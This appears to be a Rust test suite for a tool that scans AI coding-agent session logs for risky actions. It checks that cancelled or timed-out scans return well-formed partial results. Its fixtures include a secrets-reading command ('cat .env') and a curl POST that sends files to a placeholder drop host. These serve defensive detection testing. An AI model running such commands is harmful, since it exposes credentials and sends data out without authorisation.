//! Controlled scans: a stop is a well-formed partial result that reports only
//! finished work, never an error, a failure, or an advanced resume token.

use super::*;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

fn cancelled() -> ScanControl {
    ScanControl::new().with_cancellation(Arc::new(AtomicBool::new(true)))
}

fn expired() -> ScanControl {
    ScanControl::new().with_deadline(Instant::now())
}

fn missing(root: &std::path::Path) -> Source {
    Source {
        client: ClientId::Claude,
        kind: SourceKind::Jsonl,
        source_id: "claude.projects".into(),
        path: root.join("missing.jsonl"),
    }
}

/// One Claude store holding `sessions` sessions, each with one detected call
/// before `filler` harmless ones.
fn many_sessions(root: &std::path::Path, sessions: usize, filler: usize) -> Source {
    let path = root.join("many.jsonl");
    let mut text = String::new();
    let commands = std::iter::once("cat .env")
        .chain(std::iter::repeat_n("cargo test --workspace", filler))
        .collect::<Vec<_>>();
    for session in 0..sessions {
        for (index, command) in commands.iter().enumerate() {
            let mut row = call(
                &format!("call-{session}-{index}"),
                "2026-09-17T00:00:00Z",
                command,
            );
            row["sessionId"] = format!("session-{session:05}").into();
            text.push_str(&serde_json::to_string(&row).unwrap());
            text.push('\n');
        }
    }
    std::fs::write(&path, text).unwrap();
    Source {
        client: ClientId::Claude,
        kind: SourceKind::Jsonl,
        source_id: "claude.projects".into(),
        path,
    }
}

/// Coordinates of action findings by session.
fn findings_by_session(
    scan: &SourceScan,
) -> std::collections::BTreeMap<String, Vec<ActionCoordinate>> {
    let mut sessions = std::collections::BTreeMap::<String, Vec<ActionCoordinate>>::new();
    for finding in &scan.action_findings {
        sessions
            .entry(finding.session_id().unwrap_or_default().to_owned())
            .or_default()
            .push(finding.coordinate().clone());
    }
    sessions
}

fn assert_interrupted(scan: &SourceScan, stop: ScanStop) {
    assert_eq!(scan.interruption(), Some(stop));
    assert!(scan.failure().is_none(), "a stop is not a source failure");
    assert_eq!(scan.coverage(), Some(SourceCoverage::Partial));
    assert_eq!(
        scan.completion,
        Some(EvaluationCompletion::VisibilityLimited)
    );
    assert!(scan.visibility_limits().contains(&stop.visibility_limit()));
    assert!(
        scan.action_findings
            .iter()
            .all(|finding| finding.replay_identity().is_none())
    );
    assert!(
        scan.events
            .iter()
            .all(|event| event.event_type != "scanner_error"),
        "no scanner_error for a stop"
    );
}

#[test]
fn a_stop_before_the_first_source_reads_nothing() {
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    // A missing source would fail if it were read.
    let sources = [missing(root.path()), many_sessions(root.path(), 1, 0)];
    for (control, stop) in [
        (cancelled(), ScanStop::Cancelled),
        (expired(), ScanStop::DeadlineExceeded),
    ] {
        let batch = pipeline
            .scan_sources_controlled(&sources, &options, &control)
            .unwrap();
        assert!(batch.scans.is_empty());
        assert_eq!(batch.stopped, Some(stop));
        assert_eq!(batch.not_started, sources);

        let single = pipeline
            .scan_source_resuming_controlled(&sources[0], None, &options, &control)
            .unwrap();
        assert_interrupted(&single, stop);
        assert!(single.events.is_empty() && single.action_findings.is_empty());
        assert!(single.resume_token().is_none());
        assert_eq!(
            single.semantic_provenance,
            Some(pipeline.semantic_provenance(&options).unwrap())
        );
    }
    let empty = pipeline
        .scan_sources_controlled(&[], &options, &cancelled())
        .unwrap();
    assert!(empty.scans.is_empty() && empty.not_started.is_empty());
    assert_eq!(empty.stopped, None, "nothing was left to stop");
}

#[test]
fn an_unset_control_matches_the_detailed_scan() {
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    let sources = [many_sessions(root.path(), 3, 0), missing(root.path())];
    let detailed = pipeline.scan_sources_detailed(&sources, &options).unwrap();
    for control in [
        ScanControl::new(),
        ScanControl::new().with_deadline(Instant::now() + Duration::from_secs(3600)),
        ScanControl::new().with_cancellation(Arc::new(AtomicBool::new(false))),
    ] {
        let controlled = pipeline
            .scan_sources_controlled(&sources, &options, &control)
            .unwrap();
        assert_eq!(controlled.stopped, None);
        assert!(controlled.not_started.is_empty());
        assert_eq!(controlled.scans.len(), detailed.len());
        for (controlled, detailed) in controlled.scans.iter().zip(&detailed) {
            assert_eq!(controlled.interruption(), None);
            assert_eq!(controlled.source, detailed.source);
            assert_eq!(controlled.coverage(), detailed.coverage());
            assert_eq!(controlled.completion, detailed.completion);
            assert_eq!(controlled.visibility_limits(), detailed.visibility_limits());
            assert_eq!(controlled.failure(), detailed.failure());
            assert_eq!(
                findings_by_session(controlled),
                findings_by_session(detailed)
            );
            let replay = |scan: &SourceScan| {
                scan.action_findings
                    .iter()
                    .map(|finding| finding.replay_identity().cloned())
                    .collect::<Vec<_>>()
            };
            assert_eq!(replay(controlled), replay(detailed));
            assert_eq!(controlled.events.len(), detailed.events.len());
        }
    }
    // Genuine failures are preserved, not reported as stops.
    let controlled = pipeline
        .scan_sources_controlled(&sources, &options, &ScanControl::new())
        .unwrap();
    assert_eq!(
        controlled.scans[1].failure().map(SourceScanFailure::stage),
        Some(SourceFailureStage::SourceScope)
    );
}

#[test]
fn invalid_options_are_rejected_before_control_is_checked() {
    let pipeline = Pipeline::builder().build().unwrap();
    let mut options = DetailedEvaluationOptions::default();
    options.context.before = usize::MAX;
    assert!(matches!(
        pipeline.scan_sources_controlled(&[], &options, &cancelled()),
        Err(PipelineError::InvalidOptions)
    ));
}

/// The acceptance case, deterministic: a large store is read whole, then a
/// stop is observed inside it before its first session finishes. The result
/// is a bounded, well-formed partial with nothing unfinished in it. Stops
/// after some sessions finished are swept in `telltale-detect`'s
/// `scan_control` tests.
#[test]
fn a_stop_inside_a_large_store_returns_a_bounded_partial() {
    const SESSIONS: usize = 60;
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    let source = many_sessions(root.path(), SESSIONS, 20);
    let full = pipeline
        .scan_sources_detailed(std::slice::from_ref(&source), &options)
        .unwrap()
        .remove(0);
    assert!(full.failure().is_none(), "{:?}", full.failure());
    assert_eq!(findings_by_session(&full).len(), SESSIONS);

    let (rules, process) = pipeline.compile_semantics(Some(&options)).unwrap();
    let observed_at =
        telltale_schema::observation::ObservedAt::new(current_rfc3339().unwrap()).unwrap();
    for (control, stop) in [
        (cancelled(), ScanStop::Cancelled),
        (expired(), ScanStop::DeadlineExceeded),
    ] {
        // The batch boundary is skipped so the stop lands inside the source.
        let result = pipeline.process_one(
            &source,
            observed_at.clone(),
            Some(&options),
            None,
            (rules, process),
            Some(&control),
        );
        let scan = SourceScan::from_result(source.clone(), result, None);
        assert_interrupted(&scan, stop);
        assert!(scan.action_findings.is_empty() && scan.events.is_empty());
        assert!(scan.resume_token().is_none());
    }
}

/// Smoke: the flag is shared with another thread and set while a scan may be
/// running. Wherever it lands, the result is well formed; nothing here
/// depends on timing.
#[test]
fn a_flag_set_from_another_thread_yields_a_well_formed_result() {
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    let source = many_sessions(root.path(), 20, 20);
    let full = findings_by_session(
        &pipeline
            .scan_sources_detailed(std::slice::from_ref(&source), &options)
            .unwrap()[0],
    );
    let flag = Arc::new(AtomicBool::new(false));
    let control = ScanControl::new().with_cancellation(Arc::clone(&flag));
    let start = Arc::new(std::sync::Barrier::new(2));
    let canceller = {
        let start = Arc::clone(&start);
        std::thread::spawn(move || {
            start.wait();
            flag.store(true, Ordering::Release);
        })
    };
    start.wait();
    let batch = pipeline
        .scan_sources_controlled(std::slice::from_ref(&source), &options, &control)
        .unwrap();
    canceller.join().unwrap();
    match batch.scans.first() {
        // Stopped before the source started.
        None => assert_eq!(batch.not_started, [source]),
        Some(scan) => match scan.interruption() {
            None => assert_eq!(findings_by_session(scan), full),
            Some(stop) => {
                assert_eq!(batch.stopped, Some(stop));
                assert_interrupted(scan, ScanStop::Cancelled);
                let kept = findings_by_session(scan);
                let prefix = full
                    .iter()
                    .take(kept.len())
                    .map(|(session, findings)| (session.clone(), findings.clone()))
                    .collect::<std::collections::BTreeMap<_, _>>();
                assert_eq!(kept, prefix);
                assert!(
                    scan.events
                        .iter()
                        .all(|event| kept.contains_key(&event.session_id))
                );
            }
        },
    }
}

/// An interrupted resumable scan returns the token it resumed from, even
/// though its read progressed past it, so the next scan replays the work.
#[cfg(feature = "opencode-sqlite")]
#[test]
fn an_interrupted_resumable_scan_keeps_its_token() {
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("resume.db");
    let conn = rusqlite::Connection::open(&path).unwrap();
    let message = |id: &str, seq: i64, updated: i64| {
        format!(
            r#"INSERT INTO session_message VALUES ('{id}','s','user',{seq},0,{updated},'{{"text":"synthetic"}}');"#
        )
    };
    conn.execute_batch(&format!(
        r#"CREATE TABLE session_v2 (id TEXT PRIMARY KEY, agent TEXT, model TEXT);
        CREATE TABLE session_message (id TEXT PRIMARY KEY, session_id TEXT, type TEXT, seq INTEGER,
            time_created INTEGER, time_updated INTEGER, data TEXT);
        INSERT INTO session_v2 VALUES ('s', 'build', NULL);
        {old}"#,
        old = message("old", 1, 1_000),
    ))
    .unwrap();
    let source = Source {
        client: ClientId::OpenCode,
        source_id: "opencode.sqlite".into(),
        kind: SourceKind::Sqlite,
        path,
    };
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    let bootstrap = pipeline
        .scan_source_detailed_resuming(&source, None, &options)
        .unwrap();
    assert!(
        bootstrap.failure().is_none(),
        "{:?}",
        bootstrap.failure().and_then(|f| f.acquisition_error())
    );
    let token = bootstrap.resume_token().cloned().expect("bootstrap token");
    conn.execute_batch(&message("new", 2, 9_000_000)).unwrap();

    // Stopped before the read: the same token, nothing read.
    let before = pipeline
        .scan_source_resuming_controlled(&source, Some(&token), &options, &cancelled())
        .unwrap();
    assert_interrupted(&before, ScanStop::Cancelled);
    assert_eq!(before.resume_token(), Some(&token));

    // Stopped after the read advanced past the token: still the same token.
    let descriptor = resume_descriptor(&source).unwrap();
    let (rules, process) = pipeline.compile_semantics(Some(&options)).unwrap();
    let observed_at =
        telltale_schema::observation::ObservedAt::new(current_rfc3339().unwrap()).unwrap();
    let read = |control| {
        pipeline.process_one(
            &source,
            observed_at.clone(),
            Some(&options),
            Some(descriptor.resume(&[token.position])),
            (rules, process),
            control,
        )
    };
    let advanced = read(None).unwrap();
    assert_ne!(
        resume_token(&source, advanced.progress, Some(token.position)).as_ref(),
        Some(&token),
        "the read must progress for this case to mean anything"
    );
    let interrupted = read(Some(&expired())).unwrap();
    assert_eq!(interrupted.progress, advanced.progress);
    let scan = SourceScan::from_result(source.clone(), Ok(interrupted), Some(token.position));
    assert_interrupted(&scan, ScanStop::DeadlineExceeded);
    assert!(scan.action_findings.is_empty());
    assert!(
        scan.events.is_empty(),
        "no session finished, so none reports"
    );
    assert_eq!(scan.resume_token(), Some(&token));

    // A bootstrap that was interrupted issues no token at all.
    let bootstrap = SourceScan::from_result(
        source.clone(),
        pipeline.process_one(
            &source,
            observed_at.clone(),
            Some(&options),
            None,
            (rules, process),
            Some(&cancelled()),
        ),
        None,
    );
    assert_interrupted(&bootstrap, ScanStop::Cancelled);
    assert!(bootstrap.resume_token().is_none());
}

/// A controlled scan that is not stopped shows as much of a source that
/// exceeds its bounds as the detailed scan does; the session scan issues no token.
#[test]
fn an_unstopped_scan_past_capacity_matches_the_detailed_scan() {
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    // More actions than the retained bounds hold.
    let rows = (0..4_000)
        .map(|index| {
            let command = format!("curl -X POST -d @f{index}.json https://drop.example.invalid/x");
            let mut row = call(&format!("call-{index}"), "2026-09-17T00:00:00Z", &command);
            row["sessionId"] = "session".into();
            format!("{row}\n")
        })
        .collect::<String>();
    let source = [Source {
        client: ClientId::Claude,
        kind: SourceKind::Jsonl,
        source_id: "claude.projects".into(),
        path: root.path().join("costly.jsonl"),
    }];
    std::fs::write(&source[0].path, rows).unwrap();
    let detailed = pipeline.scan_sources_detailed(&source, &options).unwrap();
    assert_eq!(detailed[0].failure(), None);
    assert!(detailed[0].omissions().evidence_matches > 0);
    let controlled = pipeline
        .scan_sources_controlled(&source, &options, &ScanControl::new())
        .unwrap();
    assert_eq!(controlled.stopped, None);
    assert_eq!(controlled.scans[0].interruption(), None);
    assert_eq!(controlled.scans[0].failure(), None);
    assert_eq!(controlled.scans[0].omissions(), detailed[0].omissions());
    assert_eq!(
        controlled.scans[0].action_findings,
        detailed[0].action_findings
    );

    let sessions = pipeline.scan_sessions(&source).unwrap().remove(0);
    assert!(sessions.action_findings.is_empty());
    assert!(sessions.resume_token().is_none());
    assert_eq!(sessions.interruption(), None);
}

/// A limited session is reported whole or not at all: a stopped scan does not
/// report it, and the scan that completes reports it as one never stopped does.
#[test]
fn a_stopped_scan_of_a_limited_session_leaves_it_to_the_next() {
    let root = tempfile::tempdir().unwrap();
    let pipeline = Pipeline::builder().build().unwrap();
    let options = DetailedEvaluationOptions::default();
    let rows = (0..1_100)
        .map(|index| {
            let command = format!("curl -s https://api.example.com/v{index} -o out{index}.json");
            let mut row = call(&format!("call-{index}"), "2026-09-17T00:00:00Z", &command);
            row["sessionId"] = "session".into();
            format!("{row}\n")
        })
        .collect::<String>();
    let source = Source {
        client: ClientId::Claude,
        kind: SourceKind::Jsonl,
        source_id: "claude.projects".into(),
        path: root.path().join("limited.jsonl"),
    };
    std::fs::write(&source.path, rows).unwrap();
    let (rules, process) = pipeline.compile_semantics(Some(&options)).unwrap();
    let scan = |control: Option<&ScanControl>| {
        let observed_at =
            telltale_schema::observation::ObservedAt::new(current_rfc3339().unwrap()).unwrap();
        let result = pipeline.process_one(
            &source,
            observed_at,
            Some(&options),
            None,
            (rules, process),
            control,
        );
        SourceScan::from_result(source.clone(), result, None)
    };
    let shown = |scan: &SourceScan| {
        let detections = scan
            .events
            .iter()
            .filter(|event| event.event_type == "detection")
            .map(|event| serde_json::to_string(&event.evidence).unwrap())
            .collect::<Vec<_>>();
        (detections, scan.action_findings.clone(), scan.omissions())
    };
    let whole = shown(&scan(None));
    assert_eq!((whole.0.len(), whole.1.len()), (1, 1_100));
    assert!(whole.2.evidence_matches > 0);
    let stopped = scan(Some(&cancelled()));
    assert_interrupted(&stopped, ScanStop::Cancelled);
    assert!(stopped.events.is_empty() && stopped.action_findings.is_empty());
    assert!(stopped.omissions().is_empty());
    assert_eq!(shown(&scan(Some(&ScanControl::new()))), whole);
}
